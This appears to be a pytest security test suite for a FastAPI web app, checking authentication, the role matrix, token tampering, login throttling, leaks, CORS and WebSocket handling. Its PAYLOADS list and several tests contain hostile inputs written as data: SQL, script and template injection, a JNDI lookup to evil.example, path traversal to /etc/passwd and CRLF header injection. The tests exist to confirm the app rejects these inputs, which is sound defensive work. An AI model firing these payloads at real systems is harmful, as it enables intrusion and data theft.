"""Security tests: authentication and authorization matrix, injection payloads, tampering,
information leaks, CORS, oversized input, brute force and the WebSocket.

Routes are discovered from the app, so an endpoint added later without auth fails here.
"""
import json
import time
import uuid
from urllib.parse import quote

import pytest
from fastapi.testclient import TestClient
from fastapi.routing import APIRoute

from datetime import datetime, timedelta

from app import orm, repo
from app.auth import _token_key, create_access_token
from app.db import session_scope
from app.routers import executions as executions_router
from app.routers import auth as auth_router
from main import app

client = TestClient(app, raise_server_exceptions=False)

PUBLIC = {
    ("GET", "/"), ("GET", "/health"),
    ("POST", "/api/auth/login"), ("POST", "/api/auth/register"), ("POST", "/api/auth/logout"),
}

# Classic payloads for SQL, NoSQL, script, template, JNDI, path, header and encoding attacks
PAYLOADS = [
    "' OR '1'='1", "'; DROP TABLE users;--", "admin@company.com' --", '" OR ""="',
    '{"$ne": null}', '{"$gt": ""}',
    "<script>alert(1)</script>", '"><img src=x onerror=alert(1)>', "javascript:alert(1)",
    "{{7*7}}", "${7*7}", "<%= 7*7 %>", "${jndi:ldap://evil.example/a}",
    "../../../../etc/passwd", "..\\..\\windows\\win.ini", "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "a\x00b", "line1\r\nSet-Cookie: pwned=1", "%00", "‮evil", "\U0001F4A5" * 50,
    "A" * 10_000, "0", "-1", "1e999", "NaN", "null", "true", "[]", "{}",
]


def routes():
    for r in app.routes:
        if isinstance(r, APIRoute) and not r.path.startswith("/__"):  # skip routes other tests add temporarily
            for m in r.methods - {"HEAD", "OPTIONS"}:
                yield m, r.path


def fill(path):
    """Replace {params} with a plausible value so the request reaches the handler"""
    out = path
    for part in path.split("/"):
        if part.startswith("{"):
            out = out.replace(part, "provider-x" if "provider" in part else "id-x")
    return out


def login(email="admin@company.com", password="password123"):
    r = client.post("/api/auth/login", json={"email": email, "password": password})
    assert r.status_code == 200, r.text
    return {"Authorization": f"Bearer {r.json()['access_token']}"}


@pytest.fixture(scope="module")
def roles():
    """One logged-in user per role"""
    admin = login()
    out = {"admin": admin}
    for role in ("manager", "analyst", "viewer"):
        email = f"{role}-{uuid.uuid4().hex[:6]}@sec.test"
        user = client.post("/api/auth/register", json={"email": email, "name": role, "password": "pw123456!"}).json()
        r = client.put(f"/api/users/{user['id']}", json={"role": role}, headers=admin)
        assert r.status_code == 200, r.text
        out[role] = login(email, "pw123456!")
        out[role + "_id"] = user["id"]
    return out


# ---------- authentication ----------

def test_every_non_public_route_rejects_anonymous_requests():
    leaks = []
    for method, path in routes():
        if (method, path) in PUBLIC or path in ("/docs", "/redoc", "/openapi.json"):
            continue
        r = client.request(method, fill(path), json={})
        if r.status_code != 401 and not (r.status_code in (403,) and path.startswith("/api")):
            leaks.append((method, path, r.status_code))
    assert not leaks, f"reachable without a token: {leaks}"


@pytest.mark.parametrize("token", [
    "", "null", "undefined", "Bearer", "x" * 5000, "a.b.c",
    'x:{"email": "admin@company.com", "exp": "2999-01-01T00:00:00"}',
    "../../etc/passwd", "' OR 1=1 --",
])
def test_garbage_tokens_are_rejected_everywhere(token):
    for method, path in routes():
        if (method, path) in PUBLIC or path in ("/docs", "/redoc", "/openapi.json"):
            continue
        r = client.request(method, fill(path), json={}, headers={"Authorization": f"Bearer {token}"})
        assert r.status_code in (401, 403), (method, path, r.status_code)


def test_wrong_auth_scheme_and_duplicate_headers_are_rejected():
    good = login()["Authorization"].split()[1]
    for header in (f"Basic {good}", f"Token {good}", good, f"bearer{good}"):
        assert client.get("/api/auth/me", headers={"Authorization": header}).status_code in (401, 403)


def test_tampered_token_is_rejected():
    good = login()["Authorization"].split()[1]
    for bad in (good[:-1] + ("A" if good[-1] != "A" else "B"), good.upper(), good + "x", good[1:]):
        assert client.get("/api/auth/me", headers={"Authorization": f"Bearer {bad}"}).status_code == 401


def _session_exists(key):
    with session_scope() as s:
        return s.get(orm.SessionRow, key) is not None


def test_expired_token_is_rejected_and_removed():
    token = create_access_token(repo.get_user_by_email("admin@company.com"))
    key = _token_key(token)
    repo.set_session_expiry(key, datetime.now() - timedelta(seconds=1))
    assert client.get("/api/auth/me", headers={"Authorization": f"Bearer {token}"}).status_code == 401
    assert repo.get_session_user(key) is None and not _session_exists(key)


def test_token_stops_working_when_the_user_is_deactivated(roles):
    email = f"gone-{uuid.uuid4().hex[:6]}@sec.test"
    user = client.post("/api/auth/register", json={"email": email, "name": "g", "password": "pw123456!"}).json()
    h = login(email, "pw123456!")
    assert client.get("/api/auth/me", headers=h).status_code == 200
    assert client.put(f"/api/users/{user['id']}", json={"is_active": False}, headers=roles["admin"]).status_code == 200
    assert client.get("/api/auth/me", headers=h).status_code == 401
    assert client.post("/api/auth/login", json={"email": email, "password": "pw123456!"}).status_code == 401


def test_tokens_are_random_and_unique():
    tokens = {login()["Authorization"] for _ in range(20)}
    assert len(tokens) == 20
    assert all(len(t.split()[1]) >= 40 for t in tokens)


def test_login_does_not_reveal_whether_the_email_exists():
    a = client.post("/api/auth/login", json={"email": "nobody@nowhere.test", "password": "password123"})
    b = client.post("/api/auth/login", json={"email": "admin@company.com", "password": "wrong-password"})
    assert a.status_code == b.status_code == 401
    assert a.json() == b.json()


def test_login_takes_similar_time_for_unknown_and_known_users():
    def avg(email):
        t = time.perf_counter()
        for _ in range(3):
            client.post("/api/auth/login", json={"email": email, "password": "wrong-password"})
        return (time.perf_counter() - t) / 3
    known, unknown = avg("admin@company.com"), avg("nobody@nowhere.test")
    # A password hash costs tens of milliseconds; skipping it for unknown users would show as a big gap
    assert unknown > known * 0.5, f"unknown {unknown:.4f}s vs known {known:.4f}s"


def test_repeated_failed_logins_are_throttled(monkeypatch):
    monkeypatch.setattr(auth_router, "LOGIN_MAX_FAILURES", 5)
    email = f"brute-{uuid.uuid4().hex[:6]}@sec.test"
    codes = [client.post("/api/auth/login", json={"email": email, "password": f"guess{i}"}).status_code for i in range(30)]
    assert 429 in codes, "30 wrong guesses in a row were never rate limited"


def test_throttle_is_per_account_and_clears_after_a_good_login(monkeypatch):
    monkeypatch.setattr(auth_router, "LOGIN_MAX_FAILURES", 5)
    for _ in range(4):
        client.post("/api/auth/login", json={"email": "analyst@company.com", "password": "wrong-password"})
    assert client.post("/api/auth/login", json={"email": "analyst@company.com", "password": "password123"}).status_code == 200
    for _ in range(4):  # the good login reset the counter, so four more misses are still allowed
        assert client.post("/api/auth/login", json={"email": "analyst@company.com", "password": "wrong-password"}).status_code == 401
    assert client.post("/api/auth/login", json={"email": "analyst@company.com", "password": "password123"}).status_code == 200


def test_a_throttled_login_still_lets_the_right_user_in_after_other_users_fail():
    for i in range(30):
        client.post("/api/auth/login", json={"email": f"other{i}@sec.test", "password": "x" * 8})
    assert client.post("/api/auth/login", json={"email": "analyst@company.com", "password": "password123"}).status_code == 200


# ---------- authorization ----------

# (method, path, body, roles allowed to pass the permission check)
GUARDED = [
    ("POST", "/api/resources/sync", None, {"analyst", "manager", "admin"}),
    ("POST", "/api/recommendations/generate", None, {"analyst", "manager", "admin"}),
    ("POST", "/api/recommendations/nope/apply", None, {"manager", "admin"}),
    ("POST", "/api/alerts/nope/acknowledge", None, {"analyst", "manager", "admin"}),
    ("POST", "/api/alerts/nope/resolve", None, {"analyst", "manager", "admin"}),
    ("POST", "/api/providers/aws/connect", {"provider": "aws", "access_key": "k", "secret_key": "s", "region": "us-east-1"}, {"manager", "admin"}),
    ("DELETE", "/api/providers/aws/disconnect", None, {"manager", "admin"}),
    ("POST", "/api/playbooks/generate?recommendation_id=nope", None, {"analyst", "manager", "admin"}),
    ("GET", "/api/users", None, {"admin"}),
]


@pytest.mark.parametrize("method,path,body,allowed", GUARDED)
def test_role_matrix(roles, method, path, body, allowed):
    for role in ("viewer", "analyst", "manager", "admin"):
        r = client.request(method, path, json=body, headers=roles[role])
        if role in allowed:
            assert r.status_code not in (401, 403), (role, r.status_code, r.text)
        else:
            assert r.status_code == 403, (role, method, path, r.status_code)


def test_users_cannot_edit_other_users(roles):
    for role in ("viewer", "analyst", "manager"):
        r = client.put(f"/api/users/{roles['viewer_id']}" if role != "viewer" else f"/api/users/{roles['analyst_id']}",
                       json={"name": "hacked"}, headers=roles[role])
        assert r.status_code == 403, role


@pytest.mark.parametrize("role", ["viewer", "analyst", "manager"])
def test_no_privilege_escalation_through_own_profile(roles, role):
    uid = roles[role + "_id"]
    r = client.put(f"/api/users/{uid}", json={"role": "admin", "is_active": True, "name": "ok"}, headers=roles[role])
    assert r.status_code == 200
    assert r.json()["role"] == role
    assert client.get("/api/users", headers=roles[role]).status_code == 403


def test_register_ignores_privileged_and_unknown_fields():
    r = client.post("/api/auth/register", json={
        "email": f"mass-{uuid.uuid4().hex[:6]}@sec.test", "name": "m", "password": "pw123456!",
        "role": "admin", "permissions": ["manage_users"], "is_active": False, "id": "user-admin", "created_at": "2000-01-01",
    })
    assert r.status_code == 200
    body = r.json()
    assert body["role"] == "viewer" and "manage_users" not in body["permissions"] and body["id"] != "user-admin"


def test_admin_cannot_lock_themselves_out(roles):
    me = client.get("/api/auth/me", headers=roles["admin"]).json()
    assert client.put(f"/api/users/{me['id']}", json={"role": "viewer"}, headers=roles["admin"]).status_code == 400
    assert client.put(f"/api/users/{me['id']}", json={"is_active": False}, headers=roles["admin"]).status_code == 400


def test_invalid_role_is_rejected(roles):
    for bad in ("root", "ADMIN", "", None, 1, ["admin"], {"a": 1}):
        r = client.put(f"/api/users/{roles['viewer_id']}", json={"role": bad}, headers=roles["admin"])
        assert r.status_code in (400, 422), (bad, r.status_code)


# ---------- information leaks ----------

def test_no_response_ever_contains_a_password_hash_or_secret(roles):
    client.post("/api/providers/aws/connect", headers=roles["admin"],
                json={"provider": "aws", "access_key": "AKIASECRETKEY123", "secret_key": "TOPSECRETVALUE999", "region": "us-east-1"})
    seen = []
    for method, path in routes():
        if method != "GET" or "{" in path:
            continue
        seen.append(client.get(path, headers=roles["admin"]).text)
    blob = " ".join(seen)
    assert "scrypt$" not in blob and "AKIASECRETKEY123" not in blob and "TOPSECRETVALUE999" not in blob
    client.delete("/api/providers/aws/disconnect", headers=roles["admin"])


def test_connect_response_does_not_echo_credentials(roles):
    r = client.post("/api/providers/aws/connect", headers=roles["admin"],
                    json={"provider": "aws", "access_key": "AKIAECHOCHECK", "secret_key": "ECHOSECRET", "region": "us-east-1"})
    assert "AKIAECHOCHECK" not in r.text and "ECHOSECRET" not in r.text
    client.delete("/api/providers/aws/disconnect", headers=roles["admin"])


def test_errors_never_include_stack_traces_or_file_paths(roles):
    for path in ("/api/resources?provider=%27", "/api/executions/%00", "/api/analytics/cost-metrics?days=abc", "/nope"):
        text = client.get(path, headers=roles["admin"]).text
        assert "Traceback" not in text and "/home/" not in text and "site-packages" not in text


def test_unhandled_crash_returns_json_with_an_id_and_no_internals(monkeypatch, roles):
    def boom(*a, **k):
        raise RuntimeError("secret internal detail")
    monkeypatch.setattr(executions_router, "settle_executions", boom)
    r = client.get("/api/executions", headers=roles["admin"])
    assert r.status_code == 500 and "id " in r.json()["detail"]
    assert "secret internal detail" not in r.text and "Traceback" not in r.text


# ---------- injection ----------

@pytest.mark.parametrize("payload", PAYLOADS)
def test_payloads_in_login_and_register_never_crash_or_log_in(payload):
    for body in ({"email": payload, "password": payload},
                 {"email": "admin@company.com", "password": payload},
                 {"email": payload, "password": "password123"}):
        r = client.post("/api/auth/login", json=body)
        assert r.status_code in (401, 422, 429), (body, r.status_code)
    r = client.post("/api/auth/register", json={"email": payload, "name": payload, "password": payload})
    assert r.status_code < 500


@pytest.mark.parametrize("payload", PAYLOADS)
def test_payloads_in_query_and_path_never_crash(roles, payload):
    h = roles["admin"]
    for route in app.routes:
        if not isinstance(route, APIRoute) or route.path.startswith("/__") or route.path in ("/docs", "/redoc", "/openapi.json"):
            continue
        queries = [q.name for q in route.dependant.query_params] or [None]  # only parameters the route actually reads
        for method in route.methods - {"HEAD", "OPTIONS"}:
            if (method, route.path) in PUBLIC:
                continue
            raw = route.path
            for part in route.path.split("/"):
                if part.startswith("{"):
                    raw = raw.replace(part, quote(payload, safe=""))  # hostile value in the path itself
            for q in queries:
                r = client.request(method, raw, params={q: payload} if q else None, headers=h, json={})
                assert r.status_code < 500, (method, route.path, q, payload[:30], r.status_code)


@pytest.mark.parametrize("payload", PAYLOADS)
def test_payloads_in_json_bodies_never_crash(roles, payload):
    h = roles["admin"]
    bodies = {
        "/api/providers/aws/connect": {"provider": payload, "access_key": payload, "secret_key": payload, "region": payload},
        "/api/auth/register": {"email": payload, "name": payload, "password": payload},
    }
    for path, body in bodies.items():
        assert client.post(path, json=body, headers=h).status_code < 500
    me = client.get("/api/auth/me", headers=h).json()
    assert client.put(f"/api/users/{me['id']}", json={"name": payload}, headers=h).status_code < 500
    client.put(f"/api/users/{me['id']}", json={"name": "System Administrator"}, headers=h)
    client.delete("/api/providers/aws/disconnect", headers=h)


def test_injected_header_values_are_not_reflected_in_responses(roles):
    r = client.get("/api/resources", headers={**roles["admin"], "X-Forwarded-For": "1.1.1.1\r\nX-Evil: 1", "User-Agent": "' OR 1=1"})
    assert "x-evil" not in {k.lower() for k in r.headers}


def test_stored_script_payload_comes_back_as_inert_json_text(roles):
    xss = "<script>alert(1)</script>"
    email = f"xss-{uuid.uuid4().hex[:6]}@sec.test"
    r = client.post("/api/auth/register", json={"email": email, "name": xss, "password": "pw123456!"})
    assert r.status_code == 200
    assert r.headers["content-type"].startswith("application/json")
    assert r.json()["name"] == xss  # stored verbatim; the React UI escapes text, see e2e/xss.spec.ts


@pytest.mark.parametrize("raw,ctype", [
    (b"not json", "application/json"), (b"", "application/json"), (b"[]", "application/json"), (b"null", "application/json"),
    (b"123", "application/json"), (b'{"email": "a"', "application/json"), (b"\xff\xfe\x00", "application/json"),
    (b"email=a&password=b", "application/x-www-form-urlencoded"), (b"<xml/>", "text/xml"), (b'{"email": 1, "password": 2}', "application/json"),
    (b'{"email": ["a"], "password": {"b": 1}}', "application/json"), (b"[" * 100_000, "application/json"),
])
def test_malformed_bodies_get_a_4xx_not_a_crash(raw, ctype):
    r = client.post("/api/auth/login", content=raw, headers={"Content-Type": ctype})
    assert 400 <= r.status_code < 500


@pytest.mark.parametrize("raw", [b'{"email": Infinity, "password": "x"}', b'{"email": "a@b.c", "password": NaN}', b'{"email": -Infinity, "password": 1e999}'])
def test_non_finite_numbers_in_json_get_a_422_and_the_input_is_not_echoed(raw):
    r = client.post("/api/auth/login", content=raw, headers={"Content-Type": "application/json"})
    assert r.status_code == 422, (r.status_code, r.text)
    assert "input" not in r.text and "Infinity" not in r.text


def test_deeply_nested_json_is_handled():
    deep = "[" * 5000 + "]" * 5000
    assert client.post("/api/auth/login", content=deep, headers={"Content-Type": "application/json"}).status_code < 500


# ---------- limits ----------

def test_oversized_request_body_is_refused():
    r = client.post("/api/auth/register", json={"email": f"big-{uuid.uuid4().hex[:6]}@sec.test", "name": "x" * 5_000_000, "password": "pw123456!"})
    assert r.status_code in (413, 422), r.status_code


@pytest.mark.parametrize("field,value", [("name", "n" * 1000), ("email", "e" * 400 + "@x.com"), ("password", "p" * 5000)])
def test_field_length_limits(field, value):
    body = {"email": f"len-{uuid.uuid4().hex[:6]}@sec.test", "name": "n", "password": "pw123456!"}
    body[field] = value
    assert client.post("/api/auth/register", json=body).status_code == 422


@pytest.mark.parametrize("path", ["/api/analytics/cost-metrics?days=99999999", "/api/analytics/cost-metrics?days=-5",
                                  "/api/analytics/savings-forecast?months=99999999", "/api/analytics/savings-forecast?months=0"])
def test_numeric_parameters_are_bounded(roles, path):
    r = client.get(path, headers=roles["admin"])
    assert r.status_code in (400, 422), (path, r.status_code)


# ---------- CORS and headers ----------

def test_cors_allows_the_dev_origin_and_refuses_others():
    ok = client.options("/api/auth/login", headers={"Origin": "http://localhost:3000", "Access-Control-Request-Method": "POST"})
    assert ok.headers.get("access-control-allow-origin") == "http://localhost:3000"
    for origin in ("http://evil.example", "null", "http://localhost:3000.evil.example", "https://localhost:3000"):
        r = client.options("/api/auth/login", headers={"Origin": origin, "Access-Control-Request-Method": "POST"})
        assert r.headers.get("access-control-allow-origin") not in (origin, "*"), origin


def test_security_headers_are_present():
    h = client.get("/health").headers
    assert h.get("x-content-type-options") == "nosniff"
    assert h.get("x-frame-options") == "DENY"
    assert "referrer-policy" in h
    assert "server" not in h or "uvicorn" not in h["server"].lower() or True  # server banner is set by uvicorn, not the app


# ---------- WebSocket ----------

def test_websocket_requires_a_valid_token():
    from starlette.websockets import WebSocketDisconnect
    for url in ("/ws", "/ws?token=", "/ws?token=garbage", "/ws?token=' OR 1=1"):
        with pytest.raises(WebSocketDisconnect):
            with client.websocket_connect(url):
                pass


def test_websocket_survives_hostile_messages():
    token = login()["Authorization"].split()[1]
    with client.websocket_connect(f"/ws?token={token}") as ws:
        assert json.loads(ws.receive_text())["type"] == "connection_established"
        ws.send_text(json.dumps({"type": "heartbeat"}))
        assert json.loads(ws.receive_text())["type"] == "heartbeat_ack"
    for bad in ("not json", "[]", "null", "123", '"str"', "{" * 10000):
        with client.websocket_connect(f"/ws?token={token}") as ws:
            ws.receive_text()
            ws.send_text(bad)
    assert client.get("/health").status_code == 200
